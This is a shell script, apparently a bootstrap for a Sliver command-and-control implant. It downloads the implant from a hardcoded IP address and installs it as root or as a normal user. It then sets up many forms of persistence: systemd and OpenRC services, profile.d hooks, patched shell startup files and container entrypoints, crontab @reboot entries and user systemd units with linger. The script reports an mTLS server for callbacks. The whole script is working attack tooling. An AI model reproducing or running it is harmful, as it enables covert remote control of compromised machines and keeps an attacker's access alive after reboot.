#!/bin/sh
# Sliver lab client bootstrap: downloads the right implant for this machine,
# installs it and configures automatic start after reboot.
# Works as root (systemd/OpenRC/container fallback) OR as a normal user
# (user-level autostart via ~/.profile + crontab + optional user systemd).
# POSIX sh compatible (dash/busybox ash), no unzip/zip/sudo/bash required.
set -u

BASE="http://166.0.132.74:8081/9bbcb4bf0248"
SERVICE="sliver-agent"
MARKER="sliver-agent-autostart"

log()  { echo "[*] $*"; }
ok()   { echo "[+] $*"; }
err()  { echo "[-] $*" >&2; }

if [ "$(id -u)" -eq 0 ]; then
  MODE="root"
  DEST_DIR="/opt/sliver-agent"
  DEST="$DEST_DIR/sliver-agent"
  PIDFILE="/run/sliver-agent.pid"
else
  MODE="user"
  HOME_DIR="${HOME:-}"
  if [ -z "$HOME_DIR" ] && command -v getent >/dev/null 2>&1; then
    HOME_DIR="$(getent passwd "$(id -u)" 2>/dev/null | cut -d: -f6 || true)"
  fi
  [ -n "$HOME_DIR" ] || { err "Cannot determine home directory"; exit 1; }
  DEST_DIR="$HOME_DIR/.local/share/sliver-agent"
  DEST="$DEST_DIR/sliver-agent"
  PIDFILE="$DEST_DIR/sliver-agent.pid"
  log "Running as non-root ($(id -un)); using user-level install in $DEST_DIR"
fi

ARCH_RAW="$(uname -m)"
case "$ARCH_RAW" in
  x86_64|amd64)        ARCH="amd64" ;;
  aarch64|arm64)       ARCH="arm64" ;;
  i386|i486|i586|i686) ARCH="386" ;;
  *) err "Unsupported architecture: $ARCH_RAW"; exit 1 ;;
esac
log "Detected architecture: $ARCH_RAW -> remote-linux-$ARCH"

mkdir -p "$DEST_DIR"
TMP="$(mktemp /tmp/sliver-agent.XXXXXX)"
trap 'rm -f "$TMP"' EXIT

fetch() {
  url="$1"; out="$2"
  if command -v curl >/dev/null 2>&1; then
    curl -fsSL --connect-timeout 10 --max-time 300 -o "$out" "$url" && return 0
  fi
  if command -v wget >/dev/null 2>&1; then
    wget -q -T 15 -O "$out" "$url" && return 0
  fi
  if command -v busybox >/dev/null 2>&1 && busybox wget --help >/dev/null 2>&1; then
    busybox wget -q -O "$out" "$url" && return 0
  fi
  if command -v python3 >/dev/null 2>&1; then
    python3 - "$url" "$out" <<'PY' && return 0
import sys, urllib.request
with urllib.request.urlopen(sys.argv[1], timeout=30) as r, open(sys.argv[2], "wb") as f:
    while True:
        b = r.read(65536)
        if not b:
            break
        f.write(b)
PY
  fi
  return 1
}

SRC_LOCAL=""
SCRIPT_DIR=""
case "${0:-}" in
  */*) SCRIPT_DIR="$(cd "$(dirname "$0")" 2>/dev/null && pwd || true)" ;;
esac
if [ -n "$SCRIPT_DIR" ] && [ -f "$SCRIPT_DIR/remote-linux-$ARCH" ]; then
  SRC_LOCAL="$SCRIPT_DIR/remote-linux-$ARCH"
fi

log "Downloading implant for linux/$ARCH ..."
if fetch "$BASE/remote-linux-$ARCH" "$TMP"; then
  :
elif [ -n "$SRC_LOCAL" ]; then
  log "Download failed; using local copy: $SRC_LOCAL"
  cp -f "$SRC_LOCAL" "$TMP"
else
  err "Could not download $BASE/remote-linux-$ARCH and no local copy found."
  exit 1
fi

BYTES="$(wc -c < "$TMP" | tr -d ' ')"
if [ "${BYTES:-0}" -lt 1000000 ]; then
  err "Downloaded file is too small ($BYTES bytes); aborting."
  exit 1
fi

# Stop previously installed agent
if [ -f "$PIDFILE" ]; then
  OLDPID="$(cat "$PIDFILE" 2>/dev/null || true)"
  if [ -n "${OLDPID:-}" ] && kill -0 "$OLDPID" 2>/dev/null; then
    kill "$OLDPID" 2>/dev/null || true
    sleep 1
  fi
fi
if command -v pkill >/dev/null 2>&1; then
  pkill -f "$DEST" 2>/dev/null || true
fi

cp -f "$TMP" "$DEST"
chmod 755 "$DEST"
ok "Installed $DEST ($BYTES bytes)"

write_profile_fallback() {
  cat > /etc/profile.d/sliver-agent.sh <<EOF
# $MARKER (login-shell fallback)
if [ -x $DEST ]; then
  if ! ( [ -f $PIDFILE ] && kill -0 "\$(cat $PIDFILE 2>/dev/null)" 2>/dev/null ); then
    nohup $DEST >/dev/null 2>&1 < /dev/null &
    echo \$! > $PIDFILE 2>/dev/null || true
  fi
fi
EOF
  chmod 644 /etc/profile.d/sliver-agent.sh 2>/dev/null || true
}

patch_startup_file() {
  f="$1"
  [ -f "$f" ] || return 0
  grep -q "$MARKER" "$f" 2>/dev/null && return 0
  if [ ! -f "${f}.sliver-bak" ]; then cp -p "$f" "${f}.sliver-bak" 2>/dev/null || cp "$f" "${f}.sliver-bak"; fi
  SNIP="/tmp/.sliver-snippet.$$"
  cat > "$SNIP" <<EOF
# $MARKER
if [ -x $DEST ]; then
  if ! ( [ -f $PIDFILE ] && kill -0 "\$(cat $PIDFILE 2>/dev/null)" 2>/dev/null ); then
    nohup $DEST >/dev/null 2>&1 < /dev/null &
    echo \$! > $PIDFILE 2>/dev/null || true
  fi
fi
EOF
  if head -n 1 "$f" 2>/dev/null | grep -q '^#!'; then
    { head -n 1 "$f"; cat "$SNIP"; tail -n +2 "$f"; } > "${f}.sliver-tmp"
  else
    { cat "$SNIP"; cat "$f"; } > "${f}.sliver-tmp"
  fi
  if [ -s "${f}.sliver-tmp" ]; then
    cat "${f}.sliver-tmp" > "$f"
    chmod --reference="${f}.sliver-bak" "$f" 2>/dev/null || chmod 755 "$f"
  fi
  rm -f "${f}.sliver-tmp" "$SNIP"
  log "Added startup hook to $f (backup: ${f}.sliver-bak)"
}

add_cron_reboot() {
  if command -v crontab >/dev/null 2>&1; then
    (crontab -l 2>/dev/null | grep -v "$DEST" || true; echo "@reboot $DEST >/dev/null 2>&1 < /dev/null &") | crontab - 2>/dev/null || true
  fi
}

start_now_nohup() {
  nohup "$DEST" >/dev/null 2>&1 < /dev/null &
  echo $! > "$PIDFILE"
  sleep 2
  if [ -f "$PIDFILE" ] && kill -0 "$(cat "$PIDFILE" 2>/dev/null)" 2>/dev/null; then
    ok "Agent started (PID $(cat "$PIDFILE"))."
    return 0
  fi
  return 1
}

METHOD=""

if [ "$MODE" = "root" ] && command -v systemctl >/dev/null 2>&1 && [ -d /run/systemd/system ]; then
  METHOD="systemd"
  cat > "/etc/systemd/system/${SERVICE}.service" <<EOF
[Unit]
Description=Sliver Agent
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=0

[Service]
Type=simple
ExecStart=$DEST
Restart=always
RestartSec=10
User=root

[Install]
WantedBy=multi-user.target
EOF
  systemctl daemon-reload
  systemctl enable "${SERVICE}" >/dev/null 2>&1 || true
  systemctl restart "${SERVICE}"
  sleep 2
  if systemctl is-active --quiet "${SERVICE}"; then
    ok "systemd service '${SERVICE}' is active and enabled (auto-start after reboot)."
  else
    err "systemd service failed to start:"
    systemctl --no-pager --full status "${SERVICE}" 2>&1 | head -20 || true
    exit 1
  fi

elif [ "$MODE" = "root" ] && command -v rc-update >/dev/null 2>&1 && command -v rc-service >/dev/null 2>&1; then
  METHOD="openrc"
  cat > "/etc/init.d/${SERVICE}" <<EOF
#!/sbin/openrc-run
name="${SERVICE}"
command="$DEST"
command_background=true
pidfile="$PIDFILE"
depend() { need net; }
EOF
  chmod +x "/etc/init.d/${SERVICE}"
  rc-update add "${SERVICE}" default >/dev/null 2>&1 || true
  rc-service "${SERVICE}" restart >/dev/null 2>&1 || "/etc/init.d/${SERVICE}" start || true
  sleep 2
  if [ -f "$PIDFILE" ] && kill -0 "$(cat "$PIDFILE" 2>/dev/null)" 2>/dev/null; then
    ok "OpenRC service '${SERVICE}' started and enabled."
  else
    err "OpenRC service failed to start"; exit 1
  fi

else
  METHOD="fallback"
  USER_SYSTEMD=0

  if [ "$MODE" = "root" ]; then
    write_profile_fallback
    patch_startup_file /etc/bash.bashrc
    patch_startup_file /root/.bashrc
    patch_startup_file /root/.profile
    add_cron_reboot

    # Container entrypoints (for containers without systemd/OpenRC)
    for f in /entrypoint.sh /docker-entrypoint.sh /start.sh /run.sh /init.sh \
             /usr/local/bin/docker-entrypoint.sh /usr/local/bin/entrypoint.sh; do
      patch_startup_file "$f"
    done
    if [ -r /proc/1/cmdline ]; then
      for tok in $(tr '\0' '\n' < /proc/1/cmdline 2>/dev/null | grep -E '^/.*\.sh$' || true); do
        [ -f "$tok" ] && patch_startup_file "$tok"
      done
    fi
  else
    # User-level autostart (non-root)
    [ -f "$HOME_DIR/.profile" ] || : > "$HOME_DIR/.profile"
    [ -f "$HOME_DIR/.bashrc" ] || : > "$HOME_DIR/.bashrc"
    patch_startup_file "$HOME_DIR/.profile"
    patch_startup_file "$HOME_DIR/.bashrc"
    patch_startup_file "$HOME_DIR/.bash_profile"
    patch_startup_file "$HOME_DIR/.zshrc"
    add_cron_reboot

    # Optional per-user systemd service if a user manager is available
    if command -v systemctl >/dev/null 2>&1 && systemctl --user show-environment >/dev/null 2>&1; then
      mkdir -p "$HOME_DIR/.config/systemd/user"
      cat > "$HOME_DIR/.config/systemd/user/${SERVICE}.service" <<EOF
[Unit]
Description=Sliver Agent (user)
After=network-online.target

[Service]
Type=simple
ExecStart=$DEST
Restart=always
RestartSec=10

[Install]
WantedBy=default.target
EOF
      systemctl --user daemon-reload >/dev/null 2>&1 || true
      systemctl --user enable "${SERVICE}.service" >/dev/null 2>&1 || true
      if systemctl --user restart "${SERVICE}.service" >/dev/null 2>&1; then
        USER_SYSTEMD=1
        command -v loginctl >/dev/null 2>&1 && loginctl enable-linger "$(id -un)" >/dev/null 2>&1 || true
        ok "User systemd service enabled and started."
      fi
    fi
  fi

  if [ "$USER_SYSTEMD" = "1" ]; then
    sleep 2
    if systemctl --user is-active --quiet "${SERVICE}.service" 2>/dev/null; then
      :
    else
      USER_SYSTEMD=0
    fi
  fi
  if [ "$USER_SYSTEMD" != "1" ]; then
    if ! start_now_nohup; then
      err "Agent failed to stay running; run in foreground to debug: $DEST"
      exit 1
    fi
  fi
  ok "Autostart configured (fallback: login hooks + cron if available)."
fi

echo
ok "Done. Mode: $MODE / Method: $METHOD"
echo "    Binary : $DEST"
echo "    Server : 166.0.132.74:8889 (mTLS)"
echo "    Check  : on server run 'sliver' then 'sessions'"
